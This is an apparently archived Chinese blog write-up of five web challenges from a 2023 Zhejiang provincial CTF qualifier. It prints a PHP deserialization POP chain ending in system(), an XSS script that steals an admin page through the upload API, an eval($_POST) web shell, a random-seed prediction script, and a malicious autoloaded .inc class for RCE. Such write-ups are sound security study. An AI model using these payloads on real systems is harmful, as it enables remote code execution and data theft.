---
title: 2023浙江省省赛-初赛-web
author: AsaL1n
blog_name: A day in AsaL1n
blog_url: https://asal1n.github.io/
source_url: https://asal1n.github.io/2023/11/06/2023%E6%B5%99%E6%B1%9F%E7%9C%81%E7%9C%81%E8%B5%9B-%E5%88%9D%E8%B5%9B
published_at: '2023-11-05'
archived_at: '2026-12-29'
category: 01-web-security
tags: []
summary: 2023浙江省省赛-初赛 决赛见 1.easy-php签到题，很清楚的链子 12345678910111213141516171819202122232425262728293031323334<?phpclass AAA{
  public $cmd; public function __call($name, $arg...
license: 版权归原作者所有
content_hash: sha256:89c972efd2aa40e38661ff85041c7a269dea0e48758b85c2385165bbfc7f58da
---

> **原文标题**：2023浙江省省赛-初赛-web
> **作者 / 博客**：AsaL1n（[A day in AsaL1n](https://asal1n.github.io/)）
> **原文链接**：<https://asal1n.github.io/2023/11/06/2023%E6%B5%99%E6%B1%9F%E7%9C%81%E7%9C%81%E8%B5%9B-%E5%88%9D%E8%B5%9B>
> **发布日期**：2023-11-05 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 2023浙江省省赛-初赛

> 决赛见

## 1.easy-php

签到题，很清楚的链子

```php
<?php
class AAA{
    public $cmd;

    public function __call($name, $arguments){
        eval($this->cmd);
        return "done";
    }
}

class BBB{
    public $param1;
    public function __construct($param1){
        $this->param1 = $param1;
    }
    public function __debuginfo(){
        return [
            'debugInfo' => 'param1' . $this->param1
        ];
    }
}

class CCC{
    public $func;

    public function __toString(){
        var_dump("aaa");
        $this->func->aaa();
    }
}

if(isset($_GET['aaa'])){
    $aaa = $_GET['aaa'];
    var_dump(unserialize($aaa));
```

```
__debuginfo=》__toString=》__call=》eval
```

payload

```php
<?php
highlight_file(__FILE__);
class AAA{
    public $cmd;
}
class BBB{
    public $param1;
}
class CCC{
    public $func;
}
$a=new CCC();
$a->func=new AAA();
$a->func->cmd="system('cat /flag');";
$b=new BBB();
$b->param1=$a;
echo (serialize($b));
?>
```

## 2.my2to

上来给了源码

看关键的源码

```js
const puppeteer = require("puppeteer");

const SITE = process.env.SITE || 'http://localhost';
const ADMIN_PASSWORD = process.env.ADMIN_PASSWORD || 'YOU DONT NO IT';

const visit = async url => {
    var browser;
	try {
		    browser = await puppeteer.launch({
			headless: true,
			executablePath: "/usr/bin/chromium",
			args: ['--no-sandbox']
		  });
        page = await browser.newPage();
		await page.goto(SITE);
		await page.waitForTimeout(500);
		await page.type('#username', 'admin');
		await page.type('#password', ADMIN_PASSWORD);
		await page.click('#btn')
		await page.waitForTimeout(800);
		await page.goto(url);
		await page.waitForTimeout(3000);
		await browser.close();
	} catch (e) {
		console.log(e);
	} finally {
		if (browser) await browser.close();
	}
}
module.exports = visit
```

这里告诉我们flag在admin的页面

题目是要xss注入，外带出admin的页面

但是比赛的时候不出网，只能用其他方法

可以看到这里有一个文件上传的内容

```js
app.post("/api/report", express.json({ type: Object }), function (req, res) {

    if (!req.session.username) return res.send("Login first!");
    if(reportIpsList.has(req.ip) && reportIpsList.get(req.ip)+90 > now()){
      return res.send(`Please comeback ${reportIpsList.get(req.ip)+90-now()}s later!`);
    }
    reportIpsList.set(req.ip,now());
    const { url } = req.body;
    if (typeof url !== 'string') return res.send("Invalid URL");

    if (!url || !RegExp('^http://127\.0\.0\.1.*$').test(url)) {
      return res.status(400).send('Invalid URL');
    }
    try {
      vist(url);
      return res.send("admin has visted your url");
    } catch {
      return res.send("some error!");
    }
});
```

这里告诉可以利用文件上传的接口去上传admin

> 偷一个exp

```html
<script>
    if(document.domain != "localhost") {
      location = "http://localhost/uploads/attack.html";
    }else{
      fetch("/todo", {method: "GET", credentials: "include"})
      .then(res => res.text())
      .then(data => {
        var blob = new Blob([data], { type: 'text/plain' });
        var formData = new FormData();
        formData.append('file', blob, 'result.txt');
        fetch('/api/upload', {
          method: 'POST',
          body: formData,
        });});
}
</script>
```

这里可以外带到upload上面，可以读取flag

## 3.Can you read flag

上来提供了一个//eval($_GET[a])

直接system(“ls /“)起手，发现了存在waf

测试了以下，用passthru(“ls /“),成功rce，读一下flag，没有权限，

?a=eval($_POST[1]);这里就直接用1作为密码链接蚁剑，连上

看到有一个/readflag，下载下来，拖入ida分析

![blb1](./images/01.webp)

这里可以看到使用了time0作为种子去生成随机数，可以预测

```python
from pwnlib.tubes.process import process
import re

io = process("/readflag")

io.sendlineafter('(y/n)', b'y')
io.recvuntil(b'calcs:\n')

for i in range(200):
   try:
       data = io.recvline().decode()
       if '？' in data:
           data = re.sub(r'=', '.', data)
           data = re.sub(r'\?', ')', data)
           ans = eval(data)
           io.sendline(str(ans).encode())
       else:
           print(data)
           break
   except:
       print(data)
       break

io.interactive()
```

编译，上传到tmp目录下，执行就好了

> 看到杭电的wp是这样的

```c
int main(){
        unsigned int v3 = time(0)+10;
        unsigned int v9;
        unsigned int v10;
        srand(v3);
        int v11 = rand() % 101 + 100;
        printf("y\n");
        for (int i = 0; i < v11; ++i){
                v10 = rand() % 1000000;
                v9 = rand() % 9000000;
                printf("%d\n", v10+v9);
        }
}
```

生成10秒之后的随机数，然后重定向到readflag内

就可以得到flag

> 去年决赛考过一道类似的，这里就不说了

## 4.baby php

题目提供了一个文件上传接口

提示只有管理员才可以使用

抓包，修改cookie的admin变成1然后发包

直接fuzz，发现常规的手段都被过滤掉了，没有办法

.user.ini，ph，.htaccess后缀都杯过滤了，没有啥想法

扫一下目录，看到phpinfo.php

开启了spl_autoload

#### spl_autoload

> [php中spl_autoload详解_php技巧_脚本之家 (jb51.net)](https://www.jb51.net/article/56370.htm)

假设我们有这样一个页面

```php
<?php
spl_autoload_register(function($class) {
    $classFile = __DIR__ . '/' . $class . '.inc';
    if (file_exists($classFile)) {
        require $classFile;
    }
});
```

在这里spl_autoload_register这个函数会将目录下面的所有php或者inc文件里面的类注册成一个可执行的类

我们只需要上传一个inc文件，然后反序列化调用这个类就好了

> 由于没有环境，以下都是我根据比赛时候的感觉写的（见谅）

反序列化的点在cookie，这里最开始的cookie是这样的

```
Tzo0OiJ1c2VyIjoyOntzOjQ6Im5hbWUiO047czo4OiJpc19hZG1pbiI7Tjt9
base64解码//O:4:"user":2:{s:4:"name";N;s:8:"is_admin";N;}
```

后台对cookie的处理是这样的

```php
<?php
class user {
    public $name;
    public $is_admin;

    public function __construct() {
    $name="guess";
    $is_admin=false;
    }
    public function __destruct() {
        if($this->name=="admin"& $this->is_admin==true)
        {
           echo "win";
        }else{
            echo "false";
        }
}
}?>
```

这样就能完成一次简单的鉴权

如果我们上传了一个恶意的inc，然后加载那个类，通过对cookie的修改，就可以完成rce

bad.inc

```php
<?php
 class bad {
public $a;
    public function __destruct(){
        system($this->a);
}
}
?>
```

实例文件

```php
<?php
error_log(0);
// highlight_file(__FILE__);
// spl_autoload("./");
// include("./");
highlight_file(__FILE__);
spl_autoload_register(function($class) {
    $classFile = __DIR__ . '/' . $class . '.inc';
    if (file_exists($classFile)) {
        require $classFile;
    }
});

class user {
    public $name;
    public $is_admin;

    public function __construct() {
    $name="guess";
    $is_admin=false;
    }
    public function __destruct() {
        if($this->name=="admin"& $this->is_admin==true)
        {
           echo "win";
        }else{
            echo "false";
        }
}
}
$a=$_POST['a'];
unserialize($a);
?>
```

成功rce

![blb1](./images/02.webp)

## 5.sedobj

java学的不好，不会，会了来复现
